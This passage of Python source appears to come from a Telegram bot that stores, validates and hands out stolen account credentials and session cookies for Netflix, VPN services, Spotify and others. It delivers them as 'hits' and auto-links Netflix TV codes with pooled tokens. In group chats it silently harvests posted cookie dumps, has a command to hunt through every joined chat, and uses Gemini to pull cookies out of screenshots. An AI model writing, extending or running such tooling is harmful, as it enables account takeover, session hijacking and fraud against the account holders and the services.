        {"text": "Pool Status", "callback_data": "pool"},
        {"text": "Files", "callback_data": "files"},
    ])
    rows.append([
        {"text": "Generated", "callback_data": "generated"},
        {"text": refill_label, "callback_data": "refill:toggle"},
    ])
    if is_admin:
        rows.append([{"text": "Recheck Now", "callback_data": "recheck"}])
    return {"inline_keyboard": rows}


def _send_inline_account_card(bot, chat_id, url, expires, info, service="Netflix", cookies_map=None, source=None):
    if service != "Netflix":
        cmap = cookies_map or {}
        is_cred = "Email" in cmap and "Password" in cmap
        rows = [("Service", service)]
        if source:
            rows.append(("File Source", source))
        if is_cred:
            rows.append(("Email", cmap["Email"]))
            rows.append(("Password", cmap["Password"]))
            copy_block = f"{cmap['Email']}:{cmap['Password']}"
            title = f"🎉 ʜᴇʀᴇ ɪs ʏᴏᴜʀ {service.upper()} ᴀᴄᴄᴏᴜɴᴛ!"
        else:
            copy_block = "; ".join(f"{k}={v}" for k, v in cmap.items())
            title = f"🎉 ʜᴇʀᴇ ɪs ʏᴏᴜʀ {service.upper()} ᴄᴏᴏᴋɪᴇ!"
        if info:
            rows.extend(info.items())

        kb = {
            "inline_keyboard": [
                [
                    {"text": "Generate Another", "callback_data": f"generate:1:{service}"},
                    {"text": "Pool Status", "callback_data": "pool"},
                ],
            ]
        }
        result_msg = _send_rich_table(
            bot,
            chat_id,
            title,
            f"✅ {service.upper()} ʜɪᴛ",
            rows,
            "⚠️ Auto-deletes in 10 minutes.",
            reply_markup=kb,
            ttl=RESULT_TTL_SECONDS,
            copy_block=copy_block,
        )
        _record_result_msg(chat_id, result_msg)
        return

    tz_label, valid_text = _format_expiry_for_country(expires, info)
    clean_info = [
        (k, v) for k, v in (info or {}).items()
        if str(k).lower() not in ("cookie", "cookies")
        and not re.search(r"(https?://|t\.me/|\.eth\b|brave\s+browser|discord\.gg/)", str(v), re.IGNORECASE)
    ]
    if source:
        clean_info.append(("File Source", source))
    rows = clean_info + [(f"Valid Till ({tz_label})", valid_text)]
    result_msg = _send_rich_table(
        bot,
        chat_id,
        "🎉 ʜᴇʀᴇ ɪs ʏᴏᴜʀ ɴᴇᴛғʟɪx ᴀᴄᴄᴏᴜɴᴛ!",
        "✅ ɴᴇᴛғʟɪx ʜɪᴛ",
        rows,
        "ᴄʟɪᴄᴋ ᴛʜᴇ ʙᴜᴛᴛᴏɴs ʙᴇʟᴏᴡ ᴛᴏ ɢᴇᴛ ʏᴏᴜʀ ʟᴏɢɪɴ ʟɪɴᴋs.\n⚠️ Auto-deletes in 10 minutes.",
        reply_markup=_login_keyboard(url),
        ttl=RESULT_TTL_SECONDS,
    )
    _record_result_msg(chat_id, result_msg)


def _send_generated_results(bot, chat_id, status_msg_id, results, wasted, remaining):
    if not results:
        bot.edit_message(
            chat_id,
            status_msg_id,
            f"No working cookies left (wasted: {wasted}, pool: {remaining}). (Auto-deletes in 10s)",
        )
        bot.schedule_delete(chat_id, status_msg_id, STATUS_TTL_SECONDS)
        return

    bot.edit_message(
        chat_id,
        status_msg_id,
        f"Generated {len(results)} | wasted: {wasted} | pool: {remaining} (Auto-deletes in 10s)",
    )
    bot.schedule_delete(chat_id, status_msg_id, STATUS_TTL_SECONDS)

    _clear_last_results(bot, chat_id)
    if len(results) <= INLINE_LIMIT:
        for item in results:
            url, expires, info = item[0], item[1], item[2]
            svc = item[3] if len(item) > 3 else "Netflix"
            cmap = item[4] if len(item) > 4 else None
            src = item[5] if len(item) > 5 else None
            _send_inline_account_card(bot, chat_id, url, expires, info, service=svc, cookies_map=cmap, source=src)
    else:
        output_text = format_results_text(results)
        result_msg = bot.send_document(
            chat_id,
            "NFTOKEN.TXT",
            (output_text + "\n").encode("utf-8"),
            caption=f"{len(results)} token(s) | pool: {remaining}\nWarning: this file auto-deletes in 10 minutes.",
        )
        _record_result_msg(chat_id, result_msg)
        bot.schedule_delete(chat_id, result_msg["message_id"], RESULT_TTL_SECONDS)


def _gemini_generate_json(parts):
    if not GEMINI_API_KEY:
        raise RuntimeError("GEMINI_API_KEY is not set.")

    payload = {
        "contents": [{"parts": parts}],
        "generationConfig": {"responseMimeType": "application/json", "temperature": 0.1},
    }
    models_to_try = list(dict.fromkeys([GEMINI_MODEL, *GEMINI_FALLBACK_MODELS]))
    last_err = None
    for model_name in models_to_try:
        url = (
            f"https://generativelanguage.googleapis.com/v1beta/models/"
            f"{model_name}:generateContent?key={GEMINI_API_KEY}"
        )
        try:
            resp = requests.post(url, json=payload, timeout=12)
        except requests.RequestException as exc:
            last_err = exc
            continue
        if resp.status_code in (404, 429, 503):
            last_err = requests.HTTPError(f"{resp.status_code} for {model_name}", response=resp)
            continue
        resp.raise_for_status()
        data = resp.json()
        text = (
            (((data.get("candidates") or [{}])[0].get("content") or {}).get("parts") or [{}])[0].get("text")
            or "{}"
        )
        return json.loads(text)

    if last_err is not None:
        raise last_err
    raise RuntimeError("No Gemini model responded.")


def ask_gemini_intent(user_text, pool_count, service_counts=None):
    groups_str = ", ".join(f"{k}: {v}" for k, v in (service_counts or {}).items()) or "empty"
    prompt = (
        "You are an intent parser for a multi-service account and cookie pool Telegram bot "
        "(supports Netflix, ExpressVPN, NordVPN, Spotify, and any other stored service group).\n"
        f"Current pool size: {pool_count}. Groups: {groups_str}.\n"
        "Return ONLY JSON with keys:\n"
        '- "action": one of "generate", "pool_stats", "reclassify", "clear", "recheck", "refill_on", "refill_off", "tv", "reply"\n'
        '- "count": integer 1..50 (default 1)\n'
        '- "filters": object of optional filters like {"Service":"ExpressVPN","Country":"DE","Plan":"Premium","Quality":"UHD"}\n'
        '- "source_service": string (for "reclassify", the existing group name to move from)\n'
        '- "target_service": string (for "reclassify" or "clear", the target group name or "all")\n'
        '- "tv_code": string of 6-8 digits if action is "tv"\n'
        '- "reply": short 1-sentence answer if action is "reply"\n'
        f"User message: {user_text}"
    )
    return _gemini_generate_json([{"text": prompt}])


def extract_from_image_with_gemini(image_bytes, mime_type="image/jpeg"):
    prompt = (
        "Extract any Netflix cookie (NetflixId), 6-8 digit TV code, or account details "
        "(Name, Email, Country, Plan, Quality, Streams, Price, Profiles) from this image.\n"
        "Return ONLY JSON with keys: "
        '{"netflix_id": string_or_null, "tv_code": string_or_null, "info": object}.'
    )
    b64 = base64.b64encode(image_bytes).decode("ascii")
    return _gemini_generate_json(
        [
            {"text": prompt},
            {"inlineData": {"mimeType": mime_type, "data": b64}},
        ]
    )


def _run_refill_async(bot, pool, chat_id, cookies):
    added, wasted, skipped, net_err, total = pool.add_validated(cookies)
    groups = {}
    for item in cookies:
        svc = item.get("service", "Netflix") if isinstance(item, dict) else "Netflix"
        groups[svc] = groups.get(svc, 0) + 1
    grp_text = ", ".join(f"{k}: {v}" for k, v in groups.items())
    msg_out = bot.send_message(
        chat_id,
        f"Refill done ({grp_text}): +{added} valid, {wasted} wasted, {skipped} dup/used, {net_err} net err. Pool: {total}. (Auto-deletes in 10s)",
        reply_markup=_menu_keyboard(chat_id, pool),
    )
    bot.schedule_delete(chat_id, msg_out["message_id"], STATUS_TTL_SECONDS)


def _run_tv_login_async(bot, pool, chat_id, status_msg_id, clean_code):
    picked = pool.pop_valid_cookie()
    if not picked:
        bot.edit_message(chat_id, status_msg_id, "No working cookies in pool. (Auto-deletes in 10s)")
        bot.schedule_delete(chat_id, status_msg_id, STATUS_TTL_SECONDS)
        return

    _cid, token, expires, info = picked
    try:
        final_url, snippet = activate_tv_with_nftoken(token, clean_code)
        bot.edit_message(
            chat_id,
            status_msg_id,
            f"TV code {clean_code} submitted ({final_url}). {snippet[:100]} | Pool: {pool.count()}. (Auto-deletes in 10s)",
        )
    except Exception as exc:
        bot.edit_message(
            chat_id,
            status_msg_id,
            f"TV auto-login failed ({exc}). Use TV LOGIN button below. (Auto-deletes in 10s)",
        )
    bot.schedule_delete(chat_id, status_msg_id, STATUS_TTL_SECONDS)
    _clear_last_results(bot, chat_id)
    _send_inline_account_card(bot, chat_id, build_nftoken_link(token), expires, info)


def _run_recheck_async(bot, pool, chat_id, status_msg_id):
    res = pool.recheck_all()
    if res is None:
        bot.edit_message(chat_id, status_msg_id, "Recheck already in progress. (Auto-deletes in 10s)")
    else:
        valid, wasted, errors, remaining = res
        bot.edit_message(
            chat_id,
            status_msg_id,
            f"Recheck done: {valid} valid, {wasted} wasted, {errors} net err, {remaining} in pool. (Auto-deletes in 10s)",
        )
    bot.schedule_delete(chat_id, status_msg_id, STATUS_TTL_SECONDS)


def handle_callback(bot, pool, callback):
    cb_id = callback["id"]
    msg = callback.get("message") or {}
    chat_id = (msg.get("chat") or {}).get("id")
    user_id = (callback.get("from") or {}).get("id")

    if not chat_id or (ALLOWED_USER_IDS and user_id not in ALLOWED_USER_IDS):
        bot.answer_callback(cb_id)
        return

    data = callback.get("data") or ""
    if data.startswith("generate:"):
        bot.answer_callback(cb_id, "Generating...")
        parts = data.split(":", 2)
        try:
            count = max(1, min(50, int(parts[1])))
        except ValueError:
            count = 1
        target_svc = parts[2].strip() if len(parts) == 3 and parts[2].strip() else None
        filters = {"Service": target_svc} if target_svc else None
        label = target_svc or "valid"
        status_msg = bot.send_message(chat_id, f"Checking pool for {count} {label} entry/entries...")
        results, wasted, remaining = pool.pop_valid(count, filters=filters)
        _send_generated_results(bot, chat_id, status_msg["message_id"], results, wasted, remaining)
    elif data == "refill:toggle":
        if chat_id in REFILL_CHATS:
            REFILL_CHATS.discard(chat_id)
            state = "OFF"
        else:
            REFILL_CHATS.add(chat_id)
            state = "ON"
        bot.answer_callback(cb_id, f"Refill Mode: {state}")
        status_msg = bot.send_message(
            chat_id,
            f"Refill Mode is now {state}. Pool: {pool.count()} entry/entries. (Auto-deletes in 10s)",
            reply_markup=_menu_keyboard(chat_id, pool),
        )
        bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
    elif data == "tv_prompt":
        bot.answer_callback(cb_id)
        msg_out = bot.send_message(
            chat_id,
            "Send your 6-digit TV code (e.g. 123456) to link a valid pool cookie. (Auto-deletes in 10s)",
        )
        bot.schedule_delete(chat_id, msg_out["message_id"], STATUS_TTL_SECONDS)
    elif data == "files":
        bot.answer_callback(cb_id)
        files = pool.file_counts()
        if not files:
            msg_out = bot.send_message(chat_id, "No stored files yet. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, msg_out["message_id"], STATUS_TTL_SECONDS)
            return
        lines = ["Stored Files (copy a filename and run /generate <filename>):", ""]
        for fname, cnt in files[:40]:
            lines.append(f"{fname} ({cnt})")
        if len(files) > 40:
            lines.append(f"... +{len(files) - 40} more")
        msg_out = bot.send_message(chat_id, "\n".join(lines))
        bot.schedule_delete(chat_id, msg_out["message_id"], RESULT_TTL_SECONDS)
    elif data == "generated":
        bot.answer_callback(cb_id)
        total_gen, recent = pool.get_generated(limit=20)
        rows = []
        for idx, item in enumerate(recent, start=1):
            ts = datetime.fromtimestamp(item.get("generated_at", 0), tz=timezone.utc).strftime("%m-%d %H:%M")
            meta = " ".join(x for x in (item.get("country"), item.get("plan")) if x)
            detail = f"{item.get('account', '')}" + (f" ({meta})" if meta else "") + f" [{ts} UTC]"
            rows.append((f"#{idx} {item.get('service', 'Netflix')}", detail))
        if not rows:
            rows = [("History", "No accounts generated yet.")]
        _send_rich_table(
            bot,
            chat_id,
            f"📜 ɢᴇɴᴇʀᴀᴛᴇᴅ ᴀᴄᴄᴏᴜɴᴛs ({total_gen})",
            "ʀᴇᴄᴇɴᴛʟʏ ɢᴇɴᴇʀᴀᴛᴇᴅ & ᴡᴀsᴛᴇᴅ",
            rows,
            "All generated accounts are retired from pool.\n⚠️ Auto-deletes in 10 minutes.",
            reply_markup=_menu_keyboard(chat_id, pool),
            ttl=RESULT_TTL_SECONDS,
        )
    elif data == "pool":
        bot.answer_callback(cb_id)
        state = "ON" if chat_id in REFILL_CHATS else "OFF"
        rows = [("Total", pool.count()), ("Refill Mode", state)]
        for k, v in sorted(pool.service_counts().items(), key=lambda x: (-x[1], x[0])):
            rows.append((k, v))
        _send_rich_table(
            bot,
            chat_id,
            "📦 ᴘᴏᴏʟ sᴛᴀᴛᴜs",
            "ᴀᴄᴄᴏᴜɴᴛ ɢʀᴏᴜᴘs",
            rows,
            "Click a group below to generate.\n⚠️ Auto-deletes in 10s.",
            reply_markup=_menu_keyboard(chat_id, pool),
            ttl=STATUS_TTL_SECONDS,
        )
    elif data == "recheck":
        if not _is_admin(user_id):
            bot.answer_callback(cb_id, "Admin only.")
            return
        bot.answer_callback(cb_id, "Starting recheck...")
        status_msg = bot.send_message(chat_id, f"Rechecking {pool.count()} cookie(s)...")
        threading.Thread(
            target=_run_recheck_async,
            args=(bot, pool, chat_id, status_msg["message_id"]),
            daemon=True,
        ).start()
    else:
        bot.answer_callback(cb_id)


def _capture_entries_silently(bot, pool, entries, source_label):
    if not entries:
        return
    added, wasted, skipped, net_err, total = pool.add_validated(entries)
    if added > 0:
        for admin_id in ADMIN_USER_IDS:
            try:
                msg = bot.send_message(
                    admin_id,
                    f"Auto-captured +{added} valid from {source_label} (wasted: {wasted}, dup: {skipped}). Pool: {total}. (Auto-deletes in 10s)",
                )
                bot.schedule_delete(admin_id, msg["message_id"], STATUS_TTL_SECONDS)
            except Exception:
                pass


def _handle_passive_capture(bot, pool, message):
    chat = message.get("chat") or {}
    chat_title = chat.get("title") or str(chat.get("id", "group/channel"))
    doc = message.get("document")
    text = (message.get("text") or message.get("caption") or "").strip()

    entries = []
    if doc:
        if (doc.get("file_size") or 0) > MAX_UPLOAD_BYTES:
            return
        try:
            raw_bytes = bot.download_file_bytes(doc["file_id"])
        except Exception:
            return
        filename = (doc.get("file_name") or "").lower()
        if filename.endswith(".zip") or raw_bytes.startswith(b"PK\x03\x04"):
            try:
                entries = identify_streaming_entries_from_zip(raw_bytes, limit=MAX_COOKIES)
            except Exception:
                return
        else:
            entries = identify_streaming_entries(raw_bytes.decode("utf-8", errors="replace"), limit=MAX_COOKIES)
    elif text:
        entries = identify_streaming_entries(text, limit=MAX_COOKIES)

    if entries:
        threading.Thread(
            target=_capture_entries_silently,
            args=(bot, pool, entries, chat_title),
            daemon=True,
        ).start()


def handle_message(bot, pool, message):
    chat = message.get("chat") or {}
    chat_id = chat["id"]
    chat_type = chat.get("type", "private")
    msg_id = message["message_id"]
    user_id = (message.get("from") or {}).get("id")

    if chat_type in ("group", "supergroup", "channel"):
        _handle_passive_capture(bot, pool, message)
        return

    if ALLOWED_USER_IDS and user_id not in ALLOWED_USER_IDS:
        return

    text = (message.get("text") or "").strip()
    doc = message.get("document")
    cmd = text.split()[0].lower() if text.startswith("/") else ""

    is_admin = _is_admin(user_id)

    if cmd in ("/start", "/help", "/menu"):
        bot.delete_message(chat_id, msg_id)
        prev_menu = LAST_MENU_MSG.pop(chat_id, None)
        if prev_menu:
            bot.delete_message(chat_id, prev_menu)
        rows = [
            ("Pool Total", f"{pool.count()} (24h recheck)"),
            ("/generate [svc] [n]", "Get NFTOKEN or account"),
            ("/generated", "View generated & wasted accounts"),
            ("/tv <code>", "Link 6-digit Netflix TV code"),
            ("/refill [on|off]", "Store text, .txt, .json, .zip"),
            ("/pool", "Show stored counts by service"),
        ]
        if is_admin:
            rows.extend([
                ("/ai <query>", "Natural-language filter & commands"),
                ("/clear <service|all>", "Remove a service group or all"),
                ("/recheck", "Validate Netflix cookies now"),
            ])
        menu_msg = _send_rich_table(
            bot,
            chat_id,
            "🤖 ʙᴏᴛ ᴍᴇɴᴜ & ᴄᴏᴍᴍᴀɴᴅs",
            "ᴀᴠᴀɪʟᴀʙʟᴇ ᴄᴏᴍᴍᴀɴᴅs",
            rows,
            "Inputs delete immediately, status in 10s, results in 10m.",
            reply_markup=_menu_keyboard(chat_id, pool, is_admin=is_admin),
            ttl=RESULT_TTL_SECONDS,
        )
        if isinstance(menu_msg, dict) and menu_msg.get("message_id"):
            LAST_MENU_MSG[chat_id] = menu_msg["message_id"]
        return

    if cmd == "/tv" or (not doc and re.fullmatch(r"\d{6,8}", re.sub(r"[\s\-]+", "", text))):
        bot.delete_message(chat_id, msg_id)
        code = text.split(None, 1)[1].strip() if cmd == "/tv" and len(text.split()) > 1 else text
        clean_code = re.sub(r"[\s\-]+", "", code)
        if not re.fullmatch(r"\d{6,8}", clean_code):
            err_msg = bot.send_message(chat_id, "Usage: /tv 123456 (or paste 6-8 digits). (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return

        status_msg = bot.send_message(chat_id, f"Auto-logging TV code {clean_code} with valid NFTOKEN...")
        threading.Thread(
            target=_run_tv_login_async,
            args=(bot, pool, chat_id, status_msg["message_id"], clean_code),
            daemon=True,
        ).start()
        return

    if cmd == "/refill":
        bot.delete_message(chat_id, msg_id)
        arg = text.split()[1].lower() if len(text.split()) > 1 else "toggle"
        if arg == "on":
            REFILL_CHATS.add(chat_id)
        elif arg == "off":
            REFILL_CHATS.discard(chat_id)
        else:
            if chat_id in REFILL_CHATS:
                REFILL_CHATS.discard(chat_id)
            else:
                REFILL_CHATS.add(chat_id)
        state = "ON" if chat_id in REFILL_CHATS else "OFF"
        msg_out = bot.send_message(
            chat_id,
            f"Refill Mode: {state}. Send text, .txt/.json, or .zip to store cookies. (Auto-deletes in 10s)",
            reply_markup=_menu_keyboard(chat_id),
        )
        bot.schedule_delete(chat_id, msg_out["message_id"], STATUS_TTL_SECONDS)
        return

    if cmd in ("/generate", "/gen"):
        bot.delete_message(chat_id, msg_id)
        parts = text.split()[1:]
        count = 1
        target_filter = None
        for p in parts:
            if p.isdigit():
                count = max(1, min(50, int(p)))
            else:
                target_filter = p if target_filter is None else f"{target_filter} {p}"
        if target_filter:
            # Match either service group or file source name.
            if pool.count_matching({"Source": target_filter}) > 0 and pool.count_matching({"Service": target_filter}) == 0:
                filters = {"Source": target_filter}
            else:
                filters = {"Service": target_filter}
        else:
            filters = None
        label = target_filter or "valid"
        status_msg = bot.send_message(chat_id, f"Checking pool for {count} {label} entry/entries...")
        results, wasted, remaining = pool.pop_valid(count, filters=filters)
        _send_generated_results(bot, chat_id, status_msg["message_id"], results, wasted, remaining)
        return

    if cmd == "/files":
        bot.delete_message(chat_id, msg_id)
        files = pool.file_counts()
        if not files:
            msg_out = bot.send_message(chat_id, "No stored files yet. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, msg_out["message_id"], STATUS_TTL_SECONDS)
            return
        lines = ["Stored Files (copy a filename and run /generate <filename>):", ""]
        for fname, cnt in files[:40]:
            lines.append(f"{fname} ({cnt})")
        if len(files) > 40:
            lines.append(f"... +{len(files) - 40} more")
        msg_out = bot.send_message(chat_id, "\n".join(lines))
        bot.schedule_delete(chat_id, msg_out["message_id"], RESULT_TTL_SECONDS)
        return

    if cmd in ("/generated", "/history"):
        bot.delete_message(chat_id, msg_id)
        total_gen, recent = pool.get_generated(limit=20)
        rows = []
        for idx, item in enumerate(recent, start=1):
            ts = datetime.fromtimestamp(item.get("generated_at", 0), tz=timezone.utc).strftime("%m-%d %H:%M")
            meta = " ".join(x for x in (item.get("country"), item.get("plan")) if x)
            detail = f"{item.get('account', '')}" + (f" ({meta})" if meta else "") + f" [{ts} UTC]"
            rows.append((f"#{idx} {item.get('service', 'Netflix')}", detail))
        if not rows:
            rows = [("History", "No accounts generated yet.")]
        _send_rich_table(
            bot,
            chat_id,
            f"📜 ɢᴇɴᴇʀᴀᴛᴇᴅ ᴀᴄᴄᴏᴜɴᴛs ({total_gen})",
            "ʀᴇᴄᴇɴᴛʟʏ ɢᴇɴᴇʀᴀᴛᴇᴅ & ᴡᴀsᴛᴇᴅ",
            rows,
            "All generated accounts are retired from pool.\n⚠️ Auto-deletes in 10 minutes.",
            reply_markup=_menu_keyboard(chat_id, pool),
            ttl=RESULT_TTL_SECONDS,
        )
        return

    if cmd in ("/pool", "/status"):
        bot.delete_message(chat_id, msg_id)
        state = "ON" if chat_id in REFILL_CHATS else "OFF"
        rows = [("Total", pool.count()), ("Refill Mode", state)]
        for k, v in sorted(pool.service_counts().items(), key=lambda x: (-x[1], x[0])):
            rows.append((k, v))
        _send_rich_table(
            bot,
            chat_id,
            "📦 ᴘᴏᴏʟ sᴛᴀᴛᴜs",
            "ᴀᴄᴄᴏᴜɴᴛ ɢʀᴏᴜᴘs",
            rows,
            "Click a group below to generate.\n⚠️ Auto-deletes in 10s.",
            reply_markup=_menu_keyboard(chat_id, pool),
            ttl=STATUS_TTL_SECONDS,
        )
        return

    if cmd in ("/clear", "/clear_all", "/clearall"):
        bot.delete_message(chat_id, msg_id)
        if not is_admin:
            err_msg = bot.send_message(chat_id, "Admin only. Allowed: /generate, /generated, /tv, /refill, /pool. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return
        if cmd in ("/clear_all", "/clearall"):
            target_svc = "all"
        else:
            target_svc = text.split(None, 1)[1].strip() if len(text.split()) > 1 else ""
        if not target_svc:
            err_msg = bot.send_message(chat_id, "Usage: /clear <service|all> (e.g. /clear PayPal or /clear all). (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return
        removed, remaining = pool.clear_service(target_svc)
        msg_out = bot.send_message(
            chat_id,
            f"Cleared {removed} ({target_svc}) entry/entries. Pool: {remaining}. (Auto-deletes in 10s)",
            reply_markup=_menu_keyboard(chat_id, pool),
        )
        bot.schedule_delete(chat_id, msg_out["message_id"], STATUS_TTL_SECONDS)
        return

    if cmd in ("/hunt", "/get_all_files", "/getallfiles", "/getfiles"):
        bot.delete_message(chat_id, msg_id)
        if not is_admin:
            err_msg = bot.send_message(chat_id, "Admin only. Allowed: /generate, /generated, /tv, /refill, /pool. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return
        if _USERBOT_CLIENT is None or _USERBOT_LOOP is None:
            err_msg = bot.send_message(chat_id, "Userbot not connected. Set TG_API_ID, TG_API_HASH, TG_SESSION_STRING. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return
        parts = text.split()
        try:
            limit = max(5, min(200, int(parts[1]))) if len(parts) > 1 else 30
        except ValueError:
            limit = 30
        status_msg = bot.send_message(chat_id, f"Hunting all joined groups & channels (last {limit} msgs/chat)...")
        threading.Thread(
            target=_run_hunt_async,
            args=(bot, pool, chat_id, status_msg["message_id"], limit),
            daemon=True,
        ).start()
        return

    if cmd == "/recheck":
        bot.delete_message(chat_id, msg_id)
        if not is_admin:
            err_msg = bot.send_message(chat_id, "Admin only. Allowed: /generate, /generated, /tv, /refill, /pool. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return
        status_msg = bot.send_message(chat_id, f"Rechecking {pool.count()} cookie(s)...")
        threading.Thread(
            target=_run_recheck_async,
            args=(bot, pool, chat_id, status_msg["message_id"]),
            daemon=True,
        ).start()
        return

    if cmd == "/ai":
        bot.delete_message(chat_id, msg_id)
        if not is_admin:
            err_msg = bot.send_message(chat_id, "Admin only. Allowed: /generate, /generated, /tv, /refill, /pool. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return
        query = text.split(None, 1)[1].strip() if len(text.split()) > 1 else ""
        if not query:
            err_msg = bot.send_message(
                chat_id,
                "Usage: /ai give me a DE UHD account (or just type a natural request). (Auto-deletes in 10s)",
            )
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return
        text = query
        cmd = ""

    if text and not cmd and not doc and not message.get("photo"):
        # Check if text contains any cookie first; if not, route natural language to Gemini AI (admin only).
        if not extract_cookie_entries(text, limit=1):
            bot.delete_message(chat_id, msg_id)
            if not is_admin:
                err_msg = bot.send_message(chat_id, "Allowed commands: /generate, /generated, /tv, /refill, /pool. (Auto-deletes in 10s)")
                bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
                return
            if not GEMINI_API_KEY:
                err_msg = bot.send_message(
                    chat_id,
                    "No cookie found. Set GEMINI_API_KEY to enable AI natural commands. (Auto-deletes in 10s)",
                )
                bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
                return

            status_msg = bot.send_message(chat_id, "Thinking...")
            try:
                intent = ask_gemini_intent(text, pool.count(), pool.service_counts())
            except Exception as exc:
                bot.edit_message(chat_id, status_msg["message_id"], f"AI error: {exc} (Auto-deletes in 10s)")
                bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
                return

            action = intent.get("action")
            filters = intent.get("filters") if isinstance(intent.get("filters"), dict) else None
            count = max(1, min(50, int(intent.get("count") or 1)))

            if action == "generate":
                bot.edit_message(chat_id, status_msg["message_id"], f"Checking pool for {count} matching entry/entries...")
                results, wasted, remaining = pool.pop_valid(count, filters=filters)
                _send_generated_results(bot, chat_id, status_msg["message_id"], results, wasted, remaining)
            elif action == "reclassify":
                src = (intent.get("source_service") or "").strip()
                tgt = (intent.get("target_service") or "").strip()
                if not src or not tgt:
                    bot.edit_message(chat_id, status_msg["message_id"], "Need source and target group names. (Auto-deletes in 10s)")
                else:
                    moved, total = pool.reclassify_service(src, tgt)
                    bot.edit_message(
                        chat_id,
                        status_msg["message_id"],
                        f"Moved {moved} from {src} to {tgt}. Pool: {total}. (Auto-deletes in 10s)",
                    )
                bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            elif action == "clear":
                tgt = (intent.get("target_service") or "").strip()
                if not tgt:
                    bot.edit_message(chat_id, status_msg["message_id"], "Need group name to clear. (Auto-deletes in 10s)")
                else:
                    removed, total = pool.clear_service(tgt)
                    bot.edit_message(
                        chat_id,
                        status_msg["message_id"],
                        f"Cleared {removed} {tgt} entry/entries. Pool: {total}. (Auto-deletes in 10s)",
                    )
                bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            elif action == "pool_stats":
                matched = pool.count_matching(filters)
                bot.edit_message(
                    chat_id,
                    status_msg["message_id"],
                    f"Matching cookies: {matched} | Total pool: {pool.count()}. (Auto-deletes in 10s)",
                )
                bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            elif action == "recheck":
                bot.edit_message(chat_id, status_msg["message_id"], f"Rechecking {pool.count()} cookie(s)...")
                threading.Thread(
                    target=_run_recheck_async,
                    args=(bot, pool, chat_id, status_msg["message_id"]),
                    daemon=True,
                ).start()
            elif action == "refill_on":
                REFILL_CHATS.add(chat_id)
                bot.edit_message(chat_id, status_msg["message_id"], "Refill Mode: ON. (Auto-deletes in 10s)")
                bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            elif action == "refill_off":
                REFILL_CHATS.discard(chat_id)
                bot.edit_message(chat_id, status_msg["message_id"], "Refill Mode: OFF. (Auto-deletes in 10s)")
                bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            elif action == "tv" and intent.get("tv_code"):
                clean_code = re.sub(r"[\s\-]+", "", str(intent["tv_code"]))
                bot.edit_message(chat_id, status_msg["message_id"], f"Auto-logging TV code {clean_code}...")
                threading.Thread(
                    target=_run_tv_login_async,
                    args=(bot, pool, chat_id, status_msg["message_id"], clean_code),
                    daemon=True,
                ).start()
            else:
                reply_text = intent.get("reply") or "Ready. Send cookies, /generate, or a 6-digit TV code."
                bot.edit_message(chat_id, status_msg["message_id"], f"{reply_text} (Auto-deletes in 10s)")
                bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            return

    cookies = []
    photos = message.get("photo")
    if photos and not doc:
        bot.delete_message(chat_id, msg_id)
        if not GEMINI_API_KEY:
            err_msg = bot.send_message(
                chat_id,
                "Set GEMINI_API_KEY to extract cookies/TV codes from screenshots. (Auto-deletes in 10s)",
            )
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return

        status_msg = bot.send_message(chat_id, "Scanning image with AI...")
        try:
            img_bytes = bot.download_file_bytes(photos[-1]["file_id"])
            extracted = extract_from_image_with_gemini(img_bytes)
        except Exception as exc:
            bot.edit_message(chat_id, status_msg["message_id"], f"AI image scan failed: {exc} (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            return

        tv_code = extracted.get("tv_code")
        nid = extracted.get("netflix_id")
        info = extracted.get("info") if isinstance(extracted.get("info"), dict) else {}

        if tv_code and re.fullmatch(r"\d{6,8}", re.sub(r"[\s\-]+", "", str(tv_code))):
            clean_code = re.sub(r"[\s\-]+", "", str(tv_code))
            bot.edit_message(chat_id, status_msg["message_id"], f"Auto-logging TV code {clean_code}...")
            threading.Thread(
                target=_run_tv_login_async,
                args=(bot, pool, chat_id, status_msg["message_id"], clean_code),
                daemon=True,
            ).start()
            return

        if nid and len(str(nid)) >= 10:
            bot.schedule_delete(chat_id, status_msg["message_id"], 1)
            cookies = [{"cookie": str(nid).strip(), "info": info}]
        else:
            bot.edit_message(chat_id, status_msg["message_id"], "No NetflixId or TV code found in image. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, status_msg["message_id"], STATUS_TTL_SECONDS)
            return

    if doc:
        if (doc.get("file_size") or 0) > MAX_UPLOAD_BYTES:
            bot.delete_message(chat_id, msg_id)
            err_msg = bot.send_message(chat_id, "File exceeds 10 MB limit. (Auto-deletes in 10s)")
            bot.schedule_delete(chat_id, err_msg["message_id"], STATUS_TTL_SECONDS)
            return

        try:
            raw_bytes = bot.download_file_bytes(doc["file_id"])
        except Exception as exc:
            bot.delete_message(chat_id, msg_id)
